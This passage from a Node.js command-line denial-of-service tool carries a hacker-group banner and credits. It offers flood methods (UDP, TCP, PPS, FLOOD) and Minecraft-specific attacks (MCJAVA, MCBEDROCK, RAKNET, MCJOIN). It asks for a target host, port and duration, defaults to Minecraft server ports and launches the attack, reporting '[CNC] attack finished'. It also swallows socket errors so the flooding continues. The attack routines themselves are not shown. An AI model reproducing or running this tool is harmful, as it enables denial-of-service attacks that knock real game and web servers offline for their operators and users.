⣿⣿⡏⠀⢸⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡇⢿⣿⣿⣿⣿⣸⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡇⠀⣿⣷⢸⣿⣿⡇
⣿⣿⢳⡀⠈⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⠠⢿⣿⣿⡇⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡇⠀⣿⣿⡼⣿⣿⡇
⣿⣿⢘⡇⠀⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡛⠿⣿⣿⣽⣇⢊⢿⣿⡇⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡇⠀⣿⡏⡇⣿⣿⡇
⣿⡏⢸⣇⠀⢻⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣦⣝⠛⠿⣆⠊⣿⡇⣿⡿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠃⠀⢹⣧⣇⣿⣿⡇
⣿⣿⢸⣿⡀⠈⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣦⡀⢓⣈⣄⢹⠣⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡆⠀⣼⣿⢸⣿⣿⡇
⣿⣿⠈⣿⣧⠀⢹⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣆⠻⣿⣆⢳⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠃⠀⠻⠀⣼⣿⣿⡇
⣿⣿⡆⢸⣿⡄⠀⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣆⢻⣿⣮⠻⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠋⠀⠀⠀⠀⣿⣿⣿⡇
⣿⣿⣧⠁⢿⣿⠀⠈⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠈⣿⣿⠀⠈⠙⠿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠿⠟⠉⠀⠀⠀⠀⠀⠀⣿⣿⣿⡇
⣿⣿⣿⣆⠜⢿⣧⠀⠈⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠁⠘⣿⠀⠀⠀⠀⠀⠉⠉⠛⠛⠿⠿⠿⠿⠛⠛⠉⠉⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣿⣿⣿⠇
⣿⣿⣿⣿⣎⠎⣿⣄⠀⠸⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡟⠁⠀⠀⠈⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣿⣿⣿⠀
⣿⣿⣿⣿⣿⡄⠙⠛⠂⠀⠙⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠟⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢸⣿⣿⣿⠀
⣿⣿⣿⣿⣿⣿⡄⠀⠀⠀⠀⠀⠙⠻⢿⣿⣿⣿⣿⣿⣿⡿⠿⠛⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢸⣿⣿⣿⠀
⣿⣿⣿⣿⣿⣿⣿⣄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣾⣿⣿⣿⠀
⣿⣿⣿⣿⣿⣿⣿⣿⣦⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢠⣿⣿⣿⣿⠀
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⣄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣼⣿⣿⣿⣿⠀
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⣄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣿⣿⣿⣿⣿⠀
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⣤⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠸⢿⣿⣿⣿⡏⠀╝`));
  console.log(C.magenta('  NODE v1.1 — MC EDITION') + '  ' + C.yellow('MADE BY GHOSTBYTE443'));
  console.log(C.green('  CREDITS:') + ' PHILIPPINES CYBER EAGLE · CRIMSONSEC · NULLSEC');
  console.log('           DEATHNOTEHACKERS · DARKSIDESEC\n');
}

// ============================================================
//  CLI / INTERACTIVE
// ============================================================
async function main() {
  banner();
  console.log(C.white('L4/L7:  ') + C.gray('UDP | PPS | TCP | UDPFLOOD | PPSFLOOD | FLOOD'));
  console.log(C.white('MC:     ') + C.gray('MCJAVA | MCPING | MCBEDROCK | RAKNET | MCJOIN | MCPROTO\n'));

  const args = process.argv.slice(2);
  let method, host, port, secs;

  if (args.length >= 3) {
    method = String(args[0]).toUpperCase();
    host = args[1]; port = args[2]; secs = args[3];
  } else {
    const rl = readline.createInterface({ input: process.stdin, output: process.stdout });
    const ask = (q) => new Promise((r) => rl.question(q, r));
    method = String(await ask(C.yellow('Method  > '))).trim().toUpperCase();
    host   = String(await ask(C.yellow('Host    > '))).trim();
    port   = String(await ask(C.yellow('Port    > '))).trim();
    secs   = String(await ask(C.yellow('Seconds > '))).trim();
    rl.close();
  }

  if (!METHODS[method]) { console.log(C.red('Invalid method.')); process.exit(1); }

  // Auto-default MC ports if user leaves blank
  const isMC = /^MC|RAKNET/.test(method);
  const defaultPort = method === 'MCBEDROCK' || method === 'RAKNET' ? 19132
                    : method.startsWith('MC') ? 25565 : 80;
  const duration = (parseInt(secs, 10) || 60) * 1000;
  const p = parseInt(port, 10) || defaultPort;
  const target = { host, port: p, path: '/' };

  launch(method, target, duration);

  setTimeout(() => {
    console.log(C.green('\n[CNC] attack finished.\n'));
    process.exit(0);
  }, duration + 1500);
}

process.on('uncaughtException', (e) => {
  if (e && /EADDR|ECONN|socket/i.test(e.code || e.message || '')) return;
  console.log(C.red('[ERR] ' + (e && e.message ? e.message : e)));
});
process.on('unhandledRejection', () => {});

main().catch((e) => {
  console.log(C.red('[FATAL] ' + (e && e.message ? e.message : e)));
  process.exit(1);
});